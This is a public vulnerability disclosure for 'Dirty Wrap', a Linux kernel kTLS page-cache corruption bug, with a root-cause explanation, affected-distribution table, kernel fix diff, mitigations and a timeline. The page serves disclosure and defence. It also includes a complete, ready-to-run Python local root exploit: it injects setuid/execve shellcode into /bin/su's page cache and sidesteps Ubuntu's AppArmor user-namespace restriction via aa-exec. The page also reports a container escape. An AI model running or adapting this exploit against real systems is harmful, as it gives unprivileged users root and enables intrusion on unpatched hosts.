A bug in the Linux kernel's TLS module lets any local user change the cached contents of files it can only read. The exploit uses it to rewrite su in memory and become root on every kernel since 2018.

Disclosed
Dec 16, 2026
Project
Linux
CVE
CVE-2026-145930
CVSS 3.1
7.8
Blast radius
Universal
One script. One second. Six distros.

The same script on Ubuntu 24.04, RHEL 8.10, SLES 16.1, Debian 13, Amazon Linux 2023 and Fedora 45, each run as an unprivileged user, on the stock cloud images current on 2026-12-12.
Impact
An unprivileged user becomes root in less than a second, with perfect reliability.

Memory only: nothing touches disk, and a reboot or drop_caches restores su; until then any user can run su to get root.
Deterministic on kernels with splice_to_socket(); on older ones it wins a race in a second; lost races are harmless.
SELinux in enforcing mode doesn't stop it.
Ubuntu's AppArmor restriction doesn't help: Ubuntu loads tls itself. On 24.04, logging in loads it.
Containers
The exploit needs only unprivileged socket, pipe and splice calls, all allowed by Docker's default seccomp profile. A default container cannot load the tls module, but on hosts that load it on their own, as Ubuntu does in some cases, a container can use the bug. I used it to escape a default Docker container, with no mounts and no added capabilities, to root on the host, on Ubuntu 22.04 and 24.04.

Who is affected
Every Linux kernel since v4.20 (2018), when d829e9c4112b moved kTLS to the sk_msg interface, up to the fix, 80a141905909 in v7.4-rc6. The fix is available on all supported stable branches.

Distribution kernels can be affected outside this range: RHEL 8.10, for example, ships a 4.18 kernel that has the vulnerable code backported, and the exploit works on it.

Tested, as an unprivileged user and on default configuration:

Distribution	Kernel	Route	Result
Ubuntu 24.04.5	7.0.0-1021-aws	deterministic	root
Ubuntu 22.04 (AWS)	6.8.0-1070-aws	deterministic	root
Ubuntu 22.04 (GA kernel)	5.15.0-1125-gcp	race	root
Debian 13	6.12.121+deb13-cloud-amd64	deterministic	root
Debian 12	6.1.0-57-cloud-amd64	race	root
RHEL 10.3	6.12.0-264.22.1.el10_3	deterministic	root
RHEL 9.9	5.14.0-741.29.1.el9_9	race	root
RHEL 8.10	4.18.0-553.191.1.el8_10	race	root
SLES 16.1	6.12.0-160100.9-default	deterministic	root
SLES 15 SP7	6.4.0-150700.53.90-default	deterministic	root
openSUSE Leap 16.1	6.12.0-160100.9-default	deterministic	root
Amazon Linux 2023	6.18.65-133.195.amzn2023	deterministic	root
Fedora 45	7.3.8-300.fc45	deterministic	root
Fedora 43	7.2.15-100.fc43	deterministic	root
RHEL 7.9	3.10.0-1160.119.1.el7	—	not affected
SLES 12 SP5	4.12.14-122.339	—	not affected
The bug
kTLS is a kernel module that lets a program hand its TLS encryption to the kernel. The program turns on kTLS for one of its TCP sockets and gives the kernel the encryption key. From then on, the kernel packs whatever is sent on that socket into TLS records and encrypts them.

A record is TLS's unit of data: up to 16 KB of the program's bytes, with a short header in front and an authentication tag at the end. The kernel builds each record in an sk_msg struct: a list of the pieces of memory that hold the record's data. The kernel manages memory in pages of 4 KB, and each entry in the list says which page a piece is in, where it starts and how long it is. The list is a fixed-size array of slots, used as a ring: after the last slot comes the first one again. sg.start is the first used slot, and sg.end is the first free slot.

The sk_msg ring: slots 0 and 1 hold entries, the rest are empty; sg.start is slot 0, sg.end is slot 2; the slot after the last one is slot 0
If the program says more data is coming (the MSG_MORE flag), the kernel keeps the record open, and the program's next call adds to it. There are two ways to add data. The difference between them isn't the bug, but it is what makes the bug severe.

send() copies the program's data into memory that belongs to the record. Each record has an encryption buffer: memory that will hold the record in its encrypted form, with the header, the data and the tag. The kernel sets aside the next unused piece of that buffer, adds it to the ring, and copies the program's bytes into it, so they can be encrypted where they are. That memory exists to be written to: the kernel allocated it for this record, and nothing else uses it.

splice() does not copy the data. It moves data from one file descriptor to another by passing along the pages the data is already in. For a file, those are pages of the page cache: the kernel's in-memory copy of the file, which every program that reads or runs the file uses. When a program splices a file into a kTLS socket, the record gets an entry that points straight into the file's page-cache page. The program only needs permission to read the file. The kernel also sets aside room in the encryption buffer, for the encrypted form of that data, but it copies nothing there.

So the ring can hold two kinds of memory: memory for send() to write, and a file's pages, which the program is not allowed to write to. Hence, a write that lands in the wrong place does not just garble the program's own TLS record: it can change the page cache of any file the program can only read.

send() decides where to write from a bookmark stored in the sk_msg struct, called the cursor: sg.curr says which slot, and sg.copybreak says how far into that slot's memory. The cursor exists for bookkeeping, so that each copy can carry on where the last one ended. send() does not look at which memory it has just set aside. It writes wherever the cursor points.

That makes the cursor the only thing that prevents send() from writing to the wrong place, a job it was not built for. Nothing checks it at the moment of the write: each piece of code that adds data to a record is expected to leave it in the right place for whatever comes next. That unchecked agreement is the root cause of the vulnerability.

This is where it goes wrong. After adding its entry, the splice code moves the cursor to sg.end, the first free slot (msg_pl is the record's sk_msg):

msg_pl->sg.copybreak = 0;
msg_pl->sg.curr = msg_pl->sg.end;
That looks right: the next send() will add an entry for its memory in that slot, and the cursor will already be pointing at it.

But send() does not always add an entry. Its memory is the next unused piece of the encryption buffer, and sk_msg_clone(), which adds that piece to the ring, has a shortcut: if the ring's last entry ends exactly where the new piece begins, in the same page, it just makes that entry longer. That is the usual case for one send() after another, and there it is harmless: the cursor is already on that entry, at the end of its data, and the copy carries on into the added part.

The test only compares addresses, though. Data spliced in from somewhere else, such as a socket, passes it too if its memory ends exactly where the new piece begins, and a program can arrange that, as the next section shows. Then no entry is added, sg.end does not move, and the cursor is left on an empty slot.

The copy loop starts at the cursor and steps forward until it runs out of bytes or arrives at sg.end. It checks for sg.end only after a step, so starting there does not stop it. The empty slots have nothing to fill, so it goes all the way around the ring to the first slot in use, sg.start, and fills that entry from its beginning.

If the record began with a spliced file, that entry points into the file's page-cache page, and that is where the program's bytes land. The file on disk is untouched, but the in-memory copy that every program uses now holds bytes chosen by a program that can only read it. The cursor wraps; hence the name.

Exploiting it
The target is /bin/su. It runs as root no matter who starts it. The plan: overwrite the first 34 bytes of its code in the page cache with code that opens a root shell, then run it. The exploit only ever opens su for reading.

Setting up
The exploit finds su's entry point, the place in the file where its code starts running. It connects a TCP socket to itself and turns on kTLS, loading the tls module first if needed. Then it starts one record and keeps it open with MSG_MORE:

It splices 34 bytes of su, starting at the entry point. The record's first entry, in slot 0, now points into su's page in the page cache, and the encryption buffer gets its first chunk: room for the header, the 34 bytes and the 16-byte tag.
It sends itself 16 bytes through a socket pair and splices them in. They get the next entry, in slot 1, and the splice code moves the cursor to sg.end, the first free slot: slot 2.
The ring after the two splices: slot 0 holds 34 bytes of su's page cache, slot 1 the 16 bytes from the socket pair, the rest are empty; sg.start is slot 0; sg.end and the cursor are on slot 2
The 16 bytes are the trick. The kernel builds the record's encryption buffer in chunks, from a per-thread allocator that hands out memory in order. On their way in, the 16 bytes were copied into memory from that same allocator, so they sit right after the buffer's first chunk, and the buffer's next chunk will sit right after them. And 16 is exactly the room the first chunk had left for the tag. Like any splice, the 16 bytes need room in the buffer for their encrypted form, so they take the tag's room: their encrypted form will go there, and the tag after it. The first chunk is used up exactly, and the next piece of buffer the record uses starts at the beginning of the next chunk: where the 16 bytes end.

Memory in allocation order: the buffer's first chunk (header, 34, 16 for the tag), then the 16 spliced bytes (slot 1's memory), then the buffer's next chunk, where send()'s piece starts; the end of the spliced bytes and the start of send()'s piece are the same address
That lines up the shortcut. With 15 or 17 bytes the two would not meet, the kernel would add a new entry, and nothing would happen.

The write
Now the exploit calls send() with its 34-byte payload.

This is the call that crosses the line. sk_msg_clone() sees the new piece start where slot 1 ends and grows slot 1 instead of adding an entry. The cursor is still on slot 2, which stays empty. The copy starts there, finds nothing to fill, steps around the ring and arrives at slot 0: su's page.

The ring after send(): slot 1 grew from 16 to 50 bytes; sg.end and the cursor are still on the empty slot 2; the copy starts there, passes the empty slots and wraps around into slot 0, su's page cache
The payload is now the first 34 bytes of su's code, in the copy of su that every program on the machine runs.

Root
The exploit runs su. The kernel starts it as root and it runs the payload: setuid(0), then a shell. The whole thing takes under a second. The file on disk never changed, so dropping the page cache or rebooting brings the original su back.

Nothing here is special to su. The exploit chooses the file (anything it can open for reading), the place in the file (wherever it spliced from), and the bytes (whatever it passes to send()).

All of this needs the record to stay open across the two splices and the send. On older kernels, those without splice_to_socket(), a splice hands over one page at a time and the last page always closes the record, so one thread cannot do it. There the exploit uses a second thread, whose send() has to land between two pages of the same splice. The script tries the first way, checks whether its bytes landed, and switches to the race if they did not.

Exploitation recording
Use the arrows to play through a recording of the exploit rooting a vulnerable kernel.

Recording of the ring as the exploit roots Ubuntu 24.04
← Prev
Play
Next →
1 / 26
su's page cache
other memory
empty
start, end = sg.start, sg.end
No record yet.
Setup

System calls:
openat(…, "/bin/su", O_RDONLY|O_CLOEXEC) = 3
socket(AF_INET, SOCK_STREAM|SOCK_CLOEXEC, 0) = 4
setsockopt(4, SOL_TCP, TCP_ULP, "tls", 3) = 0
setsockopt(4, SOL_TLS, TLS_TX, {TLS_1_2_VERSION, TLS_CIPHER_AES_GCM_128, key=0…}, 40) = 0
pipe2([5, 6], O_CLOEXEC) = 0
socketpair(AF_UNIX, SOCK_STREAM|SOCK_CLOEXEC, 0, [7, 8]) = 0
Also: bind, connect, and child processes that load the tls module (in the raw trace).
The exploit opens su (fd 3), which it can only read, and makes a TCP socket (fd 4) with kTLS turned on. It will splice su's code into that socket's records.

What bpftrace recorded at this point
Recorded with bpftrace on Ubuntu 24.04.5 (kernel 7.0.0-1021-aws, no patch) while the exploit ran as an unprivileged user, in one thread. sendto() is the system call behind send(). Raw trace · bpftrace script
How this happened
The cursor arrangement dates from 2018, when kTLS was rebuilt on sk_msg (commit d829e9c4112b, v4.20). In that version splice did not touch the cursor at all. After a splice, the cursor still pointed at the slot the spliced entry had just been put in, and the next send() wrote straight over the spliced data.

That problem was reported in December 2023 and assigned CVE-2024-0646. Commit c5a595000e26 (v6.7) tried to fix it, and was also applied to the older kernels still being maintained. It is the two lines shown earlier: after a splice, move the cursor to the first free slot.

It did not fix it. Moving the cursor to the free slot protects the spliced data only if the next send() puts an entry there. The shortcut in sk_msg_clone() had been in place since 2019 (commit fda497e5f5b8, v5.1). When it is taken, the slot stays empty and the copy wraps, as described above. The 2023 commit closed the direct write and left the wrap.

So a send() after a splice has been able to write into spliced pages since v4.20: directly until the 2023 commit, and through the wrap since. Hence every kernel since v4.20 is affected, one way or another.

The fix for Dirty Wrap (commit 80a141905909, v7.4-rc6) ends the arrangement: send() no longer trusts the cursor it finds, and sets it itself before it copies. Both ways of adding data work as before.

The exploit
Run it as any user. It opens a root shell. On a fixed kernel nothing happens and it keeps retrying; interrupt it.

#!/usr/bin/env python3
"""
SPDX-License-Identifier: MIT
Copyright (c) 2026 Juan Agustin Niccolini <juanagusnicco@gmail.com>

Dirty Wrap - a page cache corruption bug in the Linux tls module.

It overwrites the page-cache pages of a root-owned setuid binary (/bin/su) with
attacker chosen bytes by abusing sk_msg_clone()'s copy-cursor handling on the
software-kTLS send path. The write never marks the page dirty, so it is not
expected to reach disk; The exploit does no damage by itself but any program
that runs `su` next becomes root. Running `echo 3 > /proc/sys/vm/drop_caches` 
(or ordinary eviction) restores the original file exactly.

Two routes reach the same primitive:
  * deterministic - kernels >= 6.5 (those with splice_to_socket); tried first
  * race          - older kernels; a helper thread interleaves sends with the
                    splice to land the same scatterlist coalescing

Run as an unprivileged user. On success it exec()s /bin/su, which now begins
with our shellcode and opens a root shell. For authorized testing only.
"""
import os
import sys
import socket
import ctypes
import threading

# --- Linux socket option / flag constants -----------------------------------
# Python's socket/os modules don't expose most of these, so the Linux ABI
# numbers are pinned here (they differ on other platforms - e.g. macOS uses a
# different MSG_DONTWAIT - so we can't read them back from the host's modules).
SOL_TCP       = 6          # IPPROTO_TCP: the setsockopt level for TCP options
TCP_ULP       = 31         # attach a kernel upper-layer protocol to the socket
SOL_TLS       = 282        # setsockopt level for kTLS (linux/tls.h)
TLS_TX        = 1          # install the transmit-side crypto_info (linux/tls.h)
MSG_MORE      = 0x8000     # "more data coming": hold the TLS record open
MSG_DONTWAIT  = 0x40       # non-blocking recv
SPLICE_F_MORE = 4          # splice "more data coming": also holds the record open

# AES-GCM-128 crypto_info with an all-zero key: version = TLS 1.2 (0x0303),
# cipher_type = 51 (TLS_CIPHER_AES_GCM_128), then 37 zero bytes (iv/key/salt/seq).
# The key never matters - the record is corrupted on purpose, not decrypted.
TLS_CRYPTO_INFO = b"\x03\x03\x33" + bytes(37)

# 34-byte x86-64 shellcode written over the ELF entry point: setuid(0) then
# execve("/bin/sh"). The next run of /bin/su (setuid root) runs it as root.
PAYLOAD = bytes.fromhex(
    "31ff"                  # xor edi, edi
    "6a69" "58"             # push 0x69 ; pop rax   (__NR_setuid)
    "0f05"                  # syscall               -> setuid(0)
    "31d2"                  # xor edx, edx
    "52"                    # push rdx              (string terminator)
    "48b82f62696e2f736800"  # movabs rax, "/bin/sh\0"
    "50"                    # push rax
    "4889e7"                # mov rdi, rsp          (rdi = "/bin/sh")
    "52"                    # push rdx              (argv NULL)
    "57"                    # push rdi              (argv[0])
    "4889e6"                # mov rsi, rsp          (rsi = argv)
    "6a3b" "58"             # push 0x3b ; pop rax   (__NR_execve)
    "0f05"                  # syscall               -> execve("/bin/sh", argv, NULL)
)

TARGET = "/bin/su"

# Switch the GIL often so the race-route helper thread can interleave tightly.
sys.setswitchinterval(1e-6)

# splice()/vmsplice() are not exposed by the os module; call them through libc.
libc = ctypes.CDLL(None)
splice = libc.splice
vmsplice = libc.vmsplice

# --- open the target and locate the code to overwrite -----------------------
target = os.open(TARGET, os.O_RDONLY)
# e_entry sits at offset 24 of the ELF64 header. For these (PIE) binaries the
# entry virtual address doubles as the file offset of the first code byte we
# patch, because the first PT_LOAD maps file offset 0 at vaddr 0.
entry_off = int.from_bytes(os.pread(target, 8, 24), "little")

# --- kTLS socket: loopback self-connect, then attach the TLS ULP ------------
sock = socket.socket()
sock.bind(("", 0))
sock.connect(sock.getsockname())
sock_fd = sock.fileno()

# Make tls.ko available even when it is not already loaded: create a bond
# interface inside a fresh user+net namespace (this autoloads bonding, which
# depends on - and so pulls in - tls). aa-exec runs it under the "rpm" AppArmor
# profile to sidestep Ubuntu's unprivileged-userns restriction; the "|| ..."
# falls back to a plain unshare on hosts where AppArmor is not in the way.
unshare_bond = "unshare -Urn ip l a x type bond 2>/dev/null"
os.system("aa-exec -p rpm " + unshare_bond + " || " + unshare_bond)

sock.setsockopt(SOL_TCP, TCP_ULP, b"tls")
sock.setsockopt(SOL_TLS, TLS_TX, TLS_CRYPTO_INFO)

# --- plumbing ---------------------------------------------------------------
pipe_r, pipe_w = os.pipe()
sp_a, sp_b = socket.socketpair()      # source of the "adjacent" TCP bytes
sp_b_fd = sp_b.fileno()

# One-byte iovec for the race route's vmsplice (iovec{base = buf, len = 1}).
gadget_buf = ctypes.create_string_buffer(4096)
gadget_iov = (ctypes.c_void_p * 2)(ctypes.addressof(gadget_buf), 1)

# Shared state between the main thread and the race-route helper:
#   step        - handshake flag driving the helper
#   payload_box - the bytes the helper should send
step = [0]
payload_box = [b"\x90"]


def race_sender():
    """Race route helper: send on `sock` when the main thread cues it."""
    while True:
        if step[0] == 1:
            sock.send(payload_box[0][:1], MSG_MORE)   # first a single byte
            step[0] = 2
        elif step[0] == 3:
            sock.send(payload_box[0], MSG_MORE)       # then the full payload
            step[0] = 4


threading.Thread(target=race_sender, daemon=True).start()


def first_wrong_byte():
    """Index of the first payload byte not yet written, or -1 once fully written."""
    cur = os.pread(target, len(PAYLOAD), entry_off)
    return next((i for i in range(len(PAYLOAD)) if cur[i] != PAYLOAD[i]), -1)


# --- main overwrite loop ----------------------------------------------------
deterministic = True
pos = first_wrong_byte()
while pos >= 0:
    # Do at most one page's worth, and never straddle a page boundary.
    n = min(len(PAYLOAD) - pos, 4096 - (entry_off + pos) % 4096)

    if deterministic:
        # Splice the target's page-cache pages into a TLS record held open with
        # MSG_MORE, splice 16 adjacent TCP-sourced bytes so the next clone
        # coalesces instead of adding a new entry, then a MSG_MORE send() whose
        # payload lands on the stale copy cursor - i.e. onto the file pages.
        os.lseek(target, entry_off + pos, 0)
        splice(target, 0, pipe_w, 0, n, 0)
        splice(pipe_r, 0, sock_fd, 0, n, SPLICE_F_MORE)
        sp_a.send(16 * b"C")
        splice(sp_b_fd, 0, pipe_w, 0, 16, 0)
        splice(pipe_r, 0, sock_fd, 0, 16, SPLICE_F_MORE)
        sock.send(PAYLOAD[pos:pos + n], MSG_MORE)
    else:
        # Race route for kernels without splice_to_socket: the helper thread's
        # two sends interleave with the splices to produce the same coalescing.
        n = min(n, 15)
        filler = 16 - n
        payload_box[0] = b"\x90" + PAYLOAD[pos:pos + n]
        step[0] = 1
        while step[0] != 2:
            pass
        sp_a.send(filler * b"C")
        os.lseek(target, entry_off + pos, 0)
        splice(target, 0, pipe_w, 0, n, 0)
        splice(sp_b_fd, 0, pipe_w, 0, filler, 0)
        vmsplice(pipe_w, gadget_iov, 1, 0)
        step[0] = 3
        splice(pipe_r, 0, sock_fd, 0, n + filler + 1, 0)
        while step[0] != 4:
            pass
        step[0] = 0

    # Flush the record, then drain anything readable without blocking.
    sock.send(b"Z")
    try:
        sock.recv(1 << 20, MSG_DONTWAIT)
    except OSError:
        pass

    # If the deterministic route made no progress this pass, drop to the race route.
    nxt = first_wrong_byte()
    if deterministic and nxt == pos:
        deterministic = False
    pos = nxt

# /bin/su's page cache now begins with our shellcode; exec it to get root.
os.execl(TARGET, TARGET)
187 lines
sha256: a9323a3c1189d1a641db3a05fc081f9ca90b662defb3ad31fb25a83255f4e5ef
$ python3 DirtyWrap.py
# id
uid=0(root) gid=1002(agus.red) groups=1002(agus.red)
To undo it, run as root: echo 3 > /proc/sys/vm/drop_caches. That drops the modified page, and su reads back from disk unchanged. Run it only on systems you are allowed to test.

The fix
The copy path always appends after the data already in the record, so it now sets the cursor there itself before cloning, instead of trusting whatever last touched the record. That covers every path that adds to a record, no matter what it did with the cursor:

--- a/net/tls/tls_sw.c
+++ b/net/tls/tls_sw.c
@@ -349,6 +349,17 @@ static int tls_clone_plaintext_msg(struct sock *sk, int required)
 	 */
 	skip = prot->prepend_size + msg_pl->sg.size;
 
+	if (msg_pl->sg.size) {
+		u32 i = msg_pl->sg.end;
+
+		sk_msg_iter_var_prev(i);
+		msg_pl->sg.curr = i;
+		msg_pl->sg.copybreak = msg_pl->sg.data[i].length;
+	} else {
+		msg_pl->sg.curr = msg_pl->sg.start;
+		msg_pl->sg.copybreak = 0;
+	}
+
 	return sk_msg_clone(sk, msg_pl, msg_en, skip, len);
 }
Introduced by d829e9c4112b (v4.20). Fixed by 80a141905909 (v7.4-rc6).

Mitigation
Until a fixed kernel is installed, prevent the vulnerable module from loading:

echo "install tls /bin/false" | sudo tee /etc/modprobe.d/dirtywrap.conf
sudo modprobe -r bonding tls
Then check that lsmod | grep -w tls prints nothing. If it prints anything, something is using the module and the mitigation did not apply.

blacklist tls is not enough: bonding loads tls as a dependency, which blacklist does not stop.
Restricting unprivileged user namespaces blocks the exploit's way of loading tls, but not systems that load it on their own, such as Ubuntu 22.04, Ubuntu 24.04 and SLES 16.1 on AWS.
The setting above also prevents bonding from loading, and disables kernel TLS for programs that use it (for example web servers configured for kTLS). Hosts that rely on either should update the kernel instead.
How does this relate to Copy Fail and Dirty Frag?
Same family, different bug: all three end in a page-cache write that a splice makes possible. Dirty Wrap is in the kernel's TLS code, so their mitigations (disabling algif_aead, or esp4, esp6 and rxrpc) do not help against it, and its mitigation does not help against them.

Timeline
2026-10-30: Kyle Zeng sends a public patch for the bug
2026-11-13: Juan Agustin Niccolini discovers the bug, develops an exploit, and finds Zeng's patch
2026-11-20: Kyle Zeng sends a second version of his patch
2026-11-20: A maintainer says he prefers it addressed at the root cause and posts a patch
2026-11-23: Niccolini says the maintainer's patch does not address the root cause and posts his
2026-11-30: Niccolini's patch is accepted by Willem de Bruijn
2026-12-03: The fix is merged into mainline
2026-12-06: The fix is released in v7.4-rc6
2026-12-14: A fix is released on all supported stable versions (6.1.195, 6.6.165, 6.12.122, 6.18.68 and 7.3.9)
2026-12-16: CVE-2026-145930 is assigned
Credits
Discovered by: Kyle Zeng, Eddy Tsalolikhin, and Juan Agustin Niccolini
Fixed by: Juan Agustin Niccolini
Exploit developed by: Juan Agustin Niccolini

Kyle Zeng was the first to send a public patch for the bug.

Thanks to Willem de Bruijn for reviewing and merging the fix.

I'm looking for a junior vulnerability research role. About me.

References
The fix: git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=80a141905909…
The commit that introduced it, d829e9c4112b: git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=d829e9c4112b
CVE announcement on linux-cve-announce: lore.kernel.org/linux-cve-announce/2026121619-CVE-2026-145930-41d3@gregkh/
The exploit on GitHub: github.com/agusnicco/DirtyWrap
